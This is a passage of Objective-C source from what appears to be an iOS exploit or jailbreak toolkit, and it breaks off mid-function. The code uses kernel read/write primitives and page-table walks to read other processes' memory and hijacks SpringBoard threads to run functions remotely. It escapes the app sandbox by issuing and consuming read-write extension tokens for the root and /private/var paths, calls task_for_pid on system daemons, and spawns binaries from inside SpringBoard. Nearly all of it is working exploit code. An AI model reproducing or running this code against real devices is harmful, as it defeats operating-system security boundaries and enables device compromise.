    if (!objcMsgSend || !mallocFn || !setjmpFn || !difftimeFn || !appClass || !windowClass || !imageClass || !imageViewClass || !stringClass || !numberClass || !animationClass)
        return RCFail(error, 164, @"SpringBoard overlay symbols were unavailable");

    NSString* iconPath = [NSBundle.mainBundle pathForResource:@"AppIcon76x76@2x~ipad" ofType:@"png"];
    if (!iconPath.length) return RCFail(error, 166, @"Terminus icon is missing from the app bundle");

    enum { RCOverlayRegisterCount = 10, RCOverlayChunkSize = RCOverlayRegisterCount * sizeof(uint64_t), RCOverlayStringCapacity = 0x200, RCOverlayBufferSize = 0x400 };
    char strings[RCOverlayStringCapacity] = {0};
    size_t length = 0, pathOffset = 0, keyXOffset = 0, keyYOffset = 0, nameXOffset = 0, nameYOffset = 0;
    if (!RCAppendCString(strings, sizeof(strings), &length, iconPath.fileSystemRepresentation, &pathOffset) || !RCAppendCString(strings, sizeof(strings), &length, "position.x", &keyXOffset) ||
        !RCAppendCString(strings, sizeof(strings), &length, "position.y", &keyYOffset) || !RCAppendCString(strings, sizeof(strings), &length, "bounce-x", &nameXOffset) ||
        !RCAppendCString(strings, sizeof(strings), &length, "bounce-y", &nameYOffset)) {
        return RCFail(error, 166, @"Terminus overlay string table is too large");
    }

    uint64_t arguments[8] = {RCOverlayBufferSize};
    uint64_t buffer = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, mallocFn, arguments, 1, NULL, 0, &buffer, error, @"overlay-malloc") || !buffer)
        return NO;
    /* SpringBoard owns this 1 KiB buffer for the overlay lifetime. setjmp
     * copies each 80-byte string-table chunk from x19-x28 into that buffer. */
    for (size_t offset = 0; offset < length; offset += RCOverlayChunkSize) {
        uint64_t savedRegisters[RCOverlayRegisterCount] = {0};
        size_t amount = MIN(sizeof(savedRegisters), length - offset);
        memcpy(savedRegisters, strings + offset, amount);
        arguments[0] = buffer + offset;
        if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, arguments, 1, savedRegisters, 10, NULL, error, @"overlay-copy"))
            return NO;
    }

    uint64_t app = 0, windows = 0, host = 0, scene = 0;
    uint64_t window = 0, path = 0, image = 0, imageView = 0, layer = 0;
#define RC_MESSAGE(receiver, selector, count, a1, a2, output) \
    RCDuoRemoteMessage(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, receiver, selector, count, a1, a2, 0, 0, output, error)
    if (!RC_MESSAGE(appClass, "sharedApplication", 0, 0, 0, &app) || !RC_MESSAGE(app, "windows", 0, 0, 0, &windows) || !RC_MESSAGE(windows, "firstObject", 0, 0, 0, &host) ||
        !RC_MESSAGE(host, "windowScene", 0, 0, 0, &scene) || !scene || !RC_MESSAGE(windowClass, "alloc", 0, 0, 0, &window) || !RC_MESSAGE(window, "initWithWindowScene:", 1, scene, 0, &window) ||
        !window || !RC_MESSAGE(window, "setUserInteractionEnabled:", 1, 0, 0, NULL) || !RC_MESSAGE(stringClass, "stringWithUTF8String:", 1, buffer + pathOffset, 0, &path) || !path ||
        !RC_MESSAGE(imageClass, "imageWithContentsOfFile:", 1, path, 0, &image) || !image)
        return NO;

    uint64_t cgImage = 0, scaledImage = 0;
    arguments[0] = 2;
    arguments[1] = 0;
    if (!RC_MESSAGE(image, "CGImage", 0, 0, 0, &cgImage) || !cgImage ||
        !RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL, error, @"icon-scale") ||
        !RC_MESSAGE(imageClass, "imageWithCGImage:scale:orientation:", 2, cgImage, 0, &scaledImage) || !scaledImage || !RC_MESSAGE(imageViewClass, "alloc", 0, 0, 0, &imageView) ||
        !RC_MESSAGE(imageView, "initWithImage:", 1, scaledImage, 0, &imageView) || !imageView || !RC_MESSAGE(window, "addSubview:", 1, imageView, 0, NULL) ||
        !RC_MESSAGE(imageView, "layer", 0, 0, 0, &layer) || !layer)
        return NO;

    BOOL (^addBounce)(size_t, size_t, int, int, uint64_t) = ^BOOL(size_t keyOffset, size_t nameOffset, int from, int to, uint64_t duration) {
      uint64_t key = 0, name = 0, animation = 0, fromValue = 0, toValue = 0;
      if (!RC_MESSAGE(stringClass, "stringWithUTF8String:", 1, buffer + keyOffset, 0, &key) || !RC_MESSAGE(stringClass, "stringWithUTF8String:", 1, buffer + nameOffset, 0, &name) ||
          !RC_MESSAGE(animationClass, "animationWithKeyPath:", 1, key, 0, &animation) || !animation || !RC_MESSAGE(numberClass, "numberWithInt:", 1, (uint64_t)from, 0, &fromValue) ||
          !RC_MESSAGE(numberClass, "numberWithInt:", 1, (uint64_t)to, 0, &toValue) || !key || !name || !fromValue || !toValue)
          return NO;
      if (!RC_MESSAGE(animation, "setFromValue:", 1, fromValue, 0, NULL) || !RC_MESSAGE(animation, "setToValue:", 1, toValue, 0, NULL)) return NO;
      uint64_t durationArguments[2] = {duration, 0};
      uint64_t repeatArguments[2] = {1000000000, 0};
      return RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, durationArguments, 2, NULL, 0, NULL, error, @"bounce-duration") &&
             RC_MESSAGE(animation, "setDuration:", 0, 0, 0, NULL) &&
             RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, repeatArguments, 2, NULL, 0, NULL, error, @"bounce-repeat") &&
             RC_MESSAGE(animation, "setRepeatDuration:", 0, 0, 0, NULL) && RC_MESSAGE(animation, "setAutoreverses:", 1, 1, 0, NULL) &&
             RC_MESSAGE(layer, "addAnimation:forKey:", 2, animation, name, NULL);
    };
    if (!addBounce(keyXOffset, nameXOffset, 50, 325, 2) || !addBounce(keyYOffset, nameYOffset, 50, 617, 3)) return NO;

    /* difftime returns the window level in floating-point register d0.
     * The following Objective-C call consumes that value without changing it. */
    arguments[0] = 1000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL, error, @"window-level") ||
        !RCDuoRemoteMessage(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, window, "setWindowLevel:", 0, 0, 0, 0, 0, NULL, error) ||
        !RCDuoRemoteMessage(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, window, "setHidden:", 1, 0, 0, 0, 0, NULL, error)) {
        return NO;
    }
#undef RC_MESSAGE
    RCLog(logger, @"RC DUO CALL overlay=PASS window=0x%016llx icon=bouncing-terminus", window);
    return YES;
}

// Physical-aperture mapping + page-table walk to read a target task's user VA
// directly through kernel R/W (no user gadgets required). Offsets and masks
// match krw_socket.m's proven socket_map_user_page implementation.
typedef struct {
    uint32_t vaBits;
    uint64_t table;
    unsigned rangeCount;
    uint64_t physStart[64];
    uint64_t virtStart[64];
    uint64_t pageCount[64];
} RCDuoApertureCache;

static uint64_t RCDuoMapPointer(uint64_t raw, uint32_t vaBits) {
    if (vaBits == 42 && raw != 0 && raw != UINT64_MAX && (raw >> 40) == 0xfffffdULL) return raw;
    return RCDemoPointerForAccess(raw);
}

static BOOL RCDuoApertureMapPhysical(RCDuoApertureCache* cache, const KRWKernelLayout* klayout, uint64_t slide, uint64_t phys, uint64_t* aliasOut) {
    if (!cache->table) {
        uint64_t tblRaw = 0;
        if (krw_kreadbuf(klayout->socketApertureTablePointer + slide, &tblRaw, 8) != KRWStatusOK || !tblRaw) return NO;
        cache->table = RCDuoMapPointer(tblRaw, cache->vaBits);
    }
    if (!cache->rangeCount) {
        uint64_t cntPtr = 0, cnt = 0;
        if (krw_kreadbuf(klayout->socketApertureCountPointer + slide, &cntPtr, 8) != KRWStatusOK || !cntPtr) return NO;
        uint64_t cntAccess = RCDemoPointerForAccess(cntPtr);
        if (krw_kreadbuf(cntAccess, &cnt, 8) != KRWStatusOK || !cnt || cnt > 64) return NO;
        cache->rangeCount = (unsigned)cnt;
    }
    for (unsigned pass = 0; pass < 2; ++pass) {
        unsigned startIdx = pass == 0 ? 0 : 1;
        unsigned endIdx = pass == 0 ? 1 : cache->rangeCount;
        for (unsigned i = startIdx; i < endIdx; ++i) {
            uint64_t entry = cache->table + (uint64_t)i * 24;
            uint64_t ps = cache->physStart[i], pc = cache->pageCount[i], vs = cache->virtStart[i];
            if (!pc) {
                if (krw_kreadbuf(entry, &ps, 8) != KRWStatusOK || krw_kreadbuf(entry + 16, &pc, 8) != KRWStatusOK) continue;
                cache->physStart[i] = ps;
                cache->pageCount[i] = pc;
            }
            if (!ps || !pc || pc > 0x100000) continue;
            if (phys < ps || phys >= ps + pc * 0x4000ULL) continue;
            if (!vs) {
                uint64_t vsRaw = 0;
                if (krw_kreadbuf(entry + 8, &vsRaw, 8) != KRWStatusOK || !vsRaw) return NO;
                vs = RCDuoMapPointer(vsRaw, cache->vaBits);
                cache->virtStart[i] = vs;
            }
            *aliasOut = vs + (phys - ps);
            return YES;
        }
    }
    return NO;
}

static BOOL RCDuoUserVAPageKernelAlias(uint64_t targetTask, uint64_t userVA, uint64_t* aliasOut, RCDuoApertureCache* cache) {
    if (!targetTask || !aliasOut) return NO;
    uint64_t map = 0, pmap = 0, rootRaw = 0, rootVA = 0;
    const KRWKernelLayout* klayout = NULL;
    KRWKernelLayout layoutCopy = {0};
    KRWInfo info = krw_info();
    if (krw_resolved_layout(&layoutCopy) != KRWStatusOK) return NO;
    klayout = &layoutCopy;
    cache->vaBits = RCDemoCurrentLayout()->kernel_va_bits;
    (void)klayout;

    uint64_t procMapOff = 0x28, mapPmapOff = 0x58;
    if (krw_kreadbuf(targetTask + procMapOff, &map, 8) != KRWStatusOK) return NO;
    map = RCDemoPointerForAccess(map);
    if (krw_kreadbuf(map + mapPmapOff, &pmap, 8) != KRWStatusOK) return NO;
    pmap = RCDemoPointerForAccess(pmap);
    if (krw_kreadbuf(pmap, &rootRaw, 8) != KRWStatusOK || !rootRaw) return NO;
    rootVA = RCDuoMapPointer(rootRaw, cache->vaBits);

    const uint64_t pageMask = 0x3fffULL;
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    const unsigned shifts[3] = {36, 25, 14};
    const uint64_t indexMasks[3] = {cache->vaBits == 42 ? 0x3fULL : 0x7ULL, 0x7ffULL, 0x7ffULL};
    uint64_t table = rootVA;
    for (unsigned level = 0; level < 3; ++level) {
        uint64_t idx = (userVA >> shifts[level]) & indexMasks[level];
        uint64_t leaf = 0;
        if (krw_kreadbuf(table + idx * 8, &leaf, 8) != KRWStatusOK || (leaf & 3) != 3) return NO;
        uint64_t alias = 0;
        if (!RCDuoApertureMapPhysical(cache, &layoutCopy, info.kernelSlide, leaf & tableMask, &alias)) return NO;
        if (level < 2) table = alias;
        else {
            *aliasOut = alias + (userVA & pageMask);
            return YES;
        }
    }
    return NO;
}

static BOOL RCDuoReadRemoteUserBytes(uint64_t targetTask, uint64_t remoteAddr, void* out, size_t len, NSError** error, NSString* label) {
    RCDuoApertureCache cache = {0};
    uint8_t* dst = (uint8_t*)out;
    size_t done = 0;
    while (done < len) {
        uint64_t cur = remoteAddr + done;
        size_t chunk = (size_t)MIN((uint64_t)(len - done), 0x4000ULL - (cur & 0x3fffULL));
        uint64_t alias = 0;
        if (!RCDuoUserVAPageKernelAlias(targetTask, cur, &alias, &cache)) {
            return RCFail(error, 204, [NSString stringWithFormat:@"%@ page-table walk failed for user VA 0x%llx", label, cur]);
        }
        if (krw_kreadbuf(alias, dst + done, chunk) != KRWStatusOK) {
            return RCFail(error, 204, [NSString stringWithFormat:@"%@ kernel read failed at alias 0x%llx", label, alias]);
        }
        done += chunk;
    }
    return YES;
}

static BOOL RCDuoWriteRemoteBytes(RCDuoAddressSpace* space, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort,
                                  RCDuoExceptionMessage* pending, BOOL* pendingActive, uint64_t setjmpFn, uint64_t remoteDst, const void* data, size_t len,
                                  NSError** error, NSString* label) {
    const uint8_t* bytes = (const uint8_t*)data;
    for (size_t offset = 0; offset < len; offset += 80) {
        uint64_t savedRegisters[10] = {0};
        size_t amount = MIN((size_t)80, len - offset);
        memcpy(savedRegisters, bytes + offset, amount);
        uint64_t arguments[1] = {remoteDst + offset};
        if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, arguments, 1, savedRegisters, 10, NULL, error, label))
            return NO;
    }
    return YES;
}

static BOOL RCDuoRunSandboxExtension(RCDuoAddressSpace* space, uint64_t targetTask, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort,
                                     RCDuoExceptionMessage* pending, BOOL* pendingActive, const char* targetName, krw_log_block_t logger, NSError** error) {
    dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW | RTLD_GLOBAL);
    uint64_t issueFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t getuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getuid");
    typedef int64_t (*ConsumeFn)(const char*);
    ConsumeFn consumeFn = (ConsumeFn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!issueFn || !setjmpFn || !mallocFn || !consumeFn) {
        return RCFail(error, 205, [NSString stringWithFormat:@"sandbox escape symbols unavailable issue=%llx consume=%p", issueFn, (void*)consumeFn]);
    }
    uint64_t uidArgs[1] = {0}, sbUid = 999999;
    RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, getuidFn, uidArgs, 0, NULL, 0, &sbUid, error, @"sbx-getuid");
    RCLog(logger, @"SBX HOOK target=%s issue=%llx consume=%p task=0x%llx targetUid=%llu ourUid=%u", targetName, issueFn, (void*)consumeFn, targetTask, (unsigned long long)sbUid, getuid());

    uint64_t mallocArgs[1] = {0x4000};
    uint64_t rbuf = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0, &rbuf, error, @"sbx-malloc") || !rbuf || rbuf > kDuoUserVAMask)
        return RCFail(error, 206, @"remote malloc failed for sandbox strings");

    char extClass[] = "com.apple.app-sandbox.read-write";
    if (!RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf, extClass, sizeof(extClass), error, @"sbx-write-class"))
        return NO;

    const char* paths[] = {
        "/",
        "/private/var",
        "/private/var/mobile",
        "/private/var/mobile/Library",
        "/private/var/mobile/Media",
        "/private/var/mobile/Library/Preferences",
        "/private/var/mobile/Containers",
    };
    int consumedCount = 0;
    NSMutableString* report = [NSMutableString stringWithFormat:@"target=%s targetUid=%llu ourUid=%u\n", targetName, (unsigned long long)sbUid, getuid()];
    for (NSUInteger pi = 0; pi < sizeof(paths)/sizeof(paths[0]); ++pi) {
        uint64_t pathAddr = rbuf + 0x200 + (uint64_t)pi * 0x100;
        const char* path = paths[pi];
        if (!RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, pathAddr, path, strlen(path) + 1, error, @"sbx-write-path"))
            return NO;
        uint64_t callArgs[4] = {(uint64_t)(uintptr_t)rbuf, pathAddr, 0, 0};
        uint64_t tokenAddr = 0;
        if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, issueFn, callArgs, 4, NULL, 0, &tokenAddr, error, @"sbx-issue")) {
            RCLog(logger, @"SBX ISSUE dispatch returned NO error=%@", error ? (*error).localizedDescription : nil);
            continue;
        }
        RCLog(logger, @"SBX ISSUE path=%s token_ptr=0x%llx", path, tokenAddr);
        if (!tokenAddr || tokenAddr > kDuoUserVAMask) continue;

        char tokenStr[1080]; memset(tokenStr, 0, sizeof(tokenStr));
        size_t tlen = 0; BOOL gotNul = NO;
        for (size_t off = 0; off < 1024; off += 16) {
            uint8_t chunk[16] = {0};
            if (!RCDuoReadRemoteUserBytes(targetTask, tokenAddr + off, chunk, 16, NULL, @"tok-rd")) break;
            memcpy(tokenStr + off, chunk, 16);
            for (int k = 0; k < 16; ++k) {
                if (chunk[k] == 0) { tlen = off + (size_t)k; gotNul = YES; break; }
            }
            if (gotNul) break;
        }
        RCLog(logger, @"SBX TOKEN path=%s gotNul=%d tlen=%zu hex0=%02x%02x%02x%02x", path, gotNul ? 1 : 0, tlen,
              (unsigned char)tokenStr[0], (unsigned char)tokenStr[1], (unsigned char)tokenStr[2], (unsigned char)tokenStr[3]);
        if (!gotNul || tlen < 16) continue;
        errno = 0;
        int64_t consumed = consumeFn(tokenStr);
        int cErr = errno;
        RCLog(logger, @"SBX CONSUME path=%s len=%zu ret=%lld errno=%d (%s)", path, tlen, (long long)consumed, cErr, strerror(cErr));
        if (consumed == 1) consumedCount++;
    }

    [report appendFormat:@"consumedCount=%d\n", consumedCount];
    RCLog(logger, @"SBX CONSUMED COUNT = %d", consumedCount);

    const char* testDirs[] = {
        "/",
        "/private/var",
        "/private/var/mobile",
        "/private/var/mobile/Library",
        "/private/var/mobile/Library/Preferences",
        "/private/var/mobile/Media",
        "/private/var/mobile/Containers/Data/Application",
        "/private/var/root",
    };
    for (int i = 0; i < 8; ++i) {
        DIR* d = opendir(testDirs[i]);
        NSString* dirNS = [NSString stringWithUTF8String:testDirs[i]];
        if (d) {
            int entries = 0;
            char namesBuf[512] = {0};
            struct dirent* ent = NULL;
            while ((ent = readdir(d)) != NULL && entries < 12) {
                if (ent->d_name[0] == '.') continue;
                if (entries < 8) {
                    if (namesBuf[0]) strlcat(namesBuf, ", ", sizeof(namesBuf));
                    strlcat(namesBuf, ent->d_name, sizeof(namesBuf));
                }
                entries++;
            }
            closedir(d);
            NSString* namesNS = [NSString stringWithUTF8String:namesBuf] ?: @"";
            RCLog(logger, @"SBX DIR OK %@ count_sample=%d names=[%@]", dirNS, entries, namesNS);
            [report appendFormat:@"DIR %@: OK (%d entries; %@)\n", dirNS, entries, namesNS];
        } else {
            int e = errno;
            RCLog(logger, @"SBX DIR FAIL %@ errno=%d", dirNS, e);
            [report appendFormat:@"DIR %@: FAIL errno=%d\n", dirNS, e];
        }
    }

    // Persistent proof file left on disk in /private/var/mobile/Media
    NSString* proofLine = [NSString stringWithFormat:@"SBX ESCAPE VERIFIED consumed=%d ourUid=%u\n", consumedCount, getuid()];
    const char* proofPath = "/private/var/mobile/Media/Terminus_sbx_proof.txt";
    int fd = open(proofPath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        write(fd, [proofLine UTF8String], strlen([proofLine UTF8String]));
        close(fd);
        RCLog(logger, @"SBX WRITE PROOF OK %@", [NSString stringWithUTF8String:proofPath]);
        [report appendString:@"WRITE /private/var/mobile/Media/Terminus_sbx_proof.txt: OK (persistent)\n"];
    } else {
        RCLog(logger, @"SBX WRITE PROOF FAIL errno=%d", errno);
        [report appendFormat:@"WRITE proof FAIL errno=%d\n", errno];
    }

    NSString* docPath = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (docPath) {
        NSString* outFile = [docPath stringByAppendingPathComponent:@"sbx_escape_proof.txt"];
        [report writeToFile:outFile atomically:YES encoding:NSUTF8StringEncoding error:nil];
    }
    if (consumedCount <= 0) {
        return RCFail(error, 207, @"sandbox_extension_consume returned non-1 for all attempted tokens");
    }
    RCLog(logger, @"SBX ESCAPE HOOK COMPLETE consumed=%d", consumedCount);
    return YES;
}


static BOOL gRCRunPtraceHelperMode = NO;
static int gRCCustomProbeMode = 0;
static pid_t gRCHelperTargetPid = 0;
static char gRCHelperExePath[1024] = {0};
static char gRCHelperOutPath[1024] = {0};



typedef struct {
    uint32_t pid;
    char name[60];
} SBPidNameEntry;

static BOOL RCDuoRunSpringBoardCustomProbe(RCDuoAddressSpace* space, uint64_t targetTask, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort,
                                           RCDuoExceptionMessage* pending, BOOL* pendingActive, const char* targetName, krw_log_block_t logger, NSError** error) {
    dlopen("/usr/lib/system/libsystem_c.dylib", RTLD_NOW | RTLD_GLOBAL);
    dlopen("/usr/lib/system/libsystem_kernel.dylib", RTLD_NOW | RTLD_GLOBAL);
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t tfpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "task_for_pid");
    uint64_t deallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "mach_port_deallocate");
    uint64_t tselfSym = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "mach_task_self_");
    uint64_t tselfFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "task_self_trap");
    uint64_t spawnFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "posix_spawn");
    uint64_t faiFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "posix_spawn_file_actions_init");
    uint64_t faaddFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "posix_spawn_file_actions_addopen");
    uint64_t fadFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "posix_spawn_file_actions_destroy");
    uint64_t waitpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "waitpid");
    uint64_t usleepFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "usleep");
    uint64_t killFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "kill");

    RCLog(logger, @"SBCUSTOM syms tfp=%llx tselfSym=%llx tselfFn=%llx spawn=%llx fai=%llx faadd=%llx",
          tfpFn, tselfSym, tselfFn, spawnFn, faiFn, faaddFn);
    if (!mallocFn || !setjmpFn || !tselfSym || !spawnFn || !faiFn || !faaddFn) {
        RCLog(logger, @"SBCUSTOM missing core symbols");
        return NO;
    }

    uint64_t mArgs[1] = {0x10000}, rbuf = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, mallocFn, mArgs, 1, NULL, 0, &rbuf, error, @"sbc-malloc") || !rbuf || rbuf > kDuoUserVAMask) {
        RCLog(logger, @"SBCUSTOM remote malloc failed");
        return NO;
    }

    uint32_t selfPort = 0;
    RCDuoReadRemoteUserBytes(targetTask, tselfSym, &selfPort, 4, NULL, @"sbc-tsym");
    if (!selfPort && tselfFn) {
        uint64_t zArgs[1] = {0}, sp = 0;
        if (RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, tselfFn, zArgs, 0, NULL, 0, &sp, NULL, @"sbc-tself")) selfPort = (uint32_t)sp;
    }
    RCLog(logger, @"SBCUSTOM SpringBoard mach_task_self port=0x%x", selfPort);

    // 1. task_for_pid from inside SpringBoard (pure lookup, dealloc immediately on success)
    if (tfpFn && selfPort && deallocFn) {
        uint32_t candPids[24]; char names[24][60];
        const char* fixedNames[] = {"SpringBoard", "launchd", "installd", "powerd", "configd", "runningboardd", "notifyd", "fseventsd", "dasd", "backboardd"};
        int nC = 0;
        for (int i = 0; i < 10 && nC < 24; i++) {
            pid_t p = RCDemoPIDForName(fixedNames[i]);
            if (p <= 0) continue;
            candPids[nC] = (uint32_t)p;
            memset(names[nC], 0, 60); strlcpy(names[nC], fixedNames[i], 60);
            nC++;
        }
        // Also write pid 1 explicitly under name launchd1 if RCDemoPIDForName missed
        for (int i = 0; i < nC; i++) {
            if (strcmp(names[i], "launchd") == 0) candPids[i] = 1;
        }
        for (int i = 0; i < nC; i++) {
            uint64_t portSlot = rbuf + 0x8000 + (uint64_t)i * 16;
            uint64_t z4[4] = {selfPort, (uint64_t)candPids[i], portSlot, 0}, kr = 0xffffffff;
            if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, tfpFn, z4, 3, NULL, 0, &kr, error, @"sbc-tfp")) {
                RCLog(logger, @"SBCUSTOM tfp dispatch fail %s", names[i]);
                break;
            }
            uint32_t tp = 0;
            RCDuoReadRemoteUserBytes(targetTask, portSlot, &tp, 4, NULL, @"sbc-tp");
            RCLog(logger, @"SBC TFP name=%s pid=%u kr=0x%llx port=0x%x", names[i], candPids[i], (unsigned long long)kr, tp);
            if (kr == 0 && tp) {
                uint64_t dArgs[2] = {selfPort, tp}, dr = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, deallocFn, dArgs, 2, NULL, 0, &dr, NULL, @"sbc-tpd");
            }
        }
    }

    // 2. posix_spawn from inside SpringBoard of existing binaries with output redirected
    struct { const char* exe; const char* arg; const char* out; } jobs[] = {
        {"/bin/ps", "ax", "/private/var/mobile/Media/rc_spawn_ps.txt"},
        {"/bin/df", "-h", "/private/var/mobile/Media/rc_spawn_df.txt"},
        {"/usr/bin/vm_stat", NULL, "/private/var/mobile/Media/rc_spawn_vmstat.txt"},
    };
    for (int j = 0; j < 3; j++) {
        uint64_t exeAddr = rbuf + 0x100, argAddr = rbuf + 0x200, outAddr = rbuf + 0x300;
        if (!RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, exeAddr, jobs[j].exe, strlen(jobs[j].exe) + 1, error, @"sbc-wexe") ||
            !RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, outAddr, jobs[j].out, strlen(jobs[j].out) + 1, error, @"sbc-wout")) continue;
        uint64_t argv[4] = {exeAddr, 0, 0, 0};
        if (jobs[j].arg) {
            if (!RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, argAddr, jobs[j].arg, strlen(jobs[j].arg) + 1, error, @"sbc-warg")) continue;
            argv[1] = argAddr;
        }
        const char* pathEnv = "PATH=/usr/bin:/bin:/usr/sbin:/sbin";
        uint64_t envp[2] = {rbuf + 0x500, 0};
        RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x500, pathEnv, strlen(pathEnv) + 1, NULL, @"sbc-wenv");
        RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x400, argv, sizeof(argv), NULL, @"sbc-wargv");
        RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x440, envp, sizeof(envp), NULL, @"sbc-wenvp");
        uint64_t zeros[2] = {0, 0};
        RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x600, zeros, 16, NULL, @"sbc-wfa0");

        uint64_t a1[2] = {rbuf + 0x600, 0}, rInit = 999;
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, faiFn, a1, 1, NULL, 0, &rInit, NULL, @"sbc-fai");
        uint64_t a2[5] = {rbuf + 0x600, 1, outAddr, 0x601, 0644}, rA1 = 999;
        uint64_t rA2 = 999;
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, faaddFn, a2, 5, NULL, 0, &rA1, NULL, @"sbc-fa1");
        a2[1] = 2;
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, faaddFn, a2, 5, NULL, 0, &rA2, NULL, @"sbc-fa2");
        uint64_t sa[6] = {rbuf + 0x700, exeAddr, rbuf + 0x600, 0, rbuf + 0x400, rbuf + 0x440}, spRet = 999;
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, spawnFn, sa, 6, NULL, 0, &spRet, error, @"sbc-spawn");
        int spPid = 0;
        RCDuoReadRemoteUserBytes(targetTask, rbuf + 0x700, &spPid, 4, NULL, @"sbc-spid");
        RCLog(logger, @"SBC SPAWN exe=%s fai=%llu fa1=%llu fa2=%llu ret=%llu spawnPid=%d",
              jobs[j].exe, (unsigned long long)rInit, (unsigned long long)rA1, (unsigned long long)rA2, (unsigned long long)spRet, spPid);
        if ((int)spRet == 0 && spPid > 1 && waitpidFn && usleepFn && killFn) {
            int reaped = 0, status = 0;
            for (int wi = 0; wi < 15; wi++) {
                uint64_t wa[3] = {(uint64_t)spPid, rbuf + 0x708, 1}, wr = 0;
                if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, waitpidFn, wa, 3, NULL, 0, &wr, NULL, @"sbc-wp")) break;
                if ((int)wr == spPid) { RCDuoReadRemoteUserBytes(targetTask, rbuf + 0x708, &status, 4, NULL, @"sbc-wst"); reaped = 1; break; }
                uint64_t ua[1] = {100000};
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, usleepFn, ua, 1, NULL, 0, NULL, NULL, @"sbc-us");
            }
            if (!reaped) {
                uint64_t ka[2] = {(uint64_t)spPid, 9};
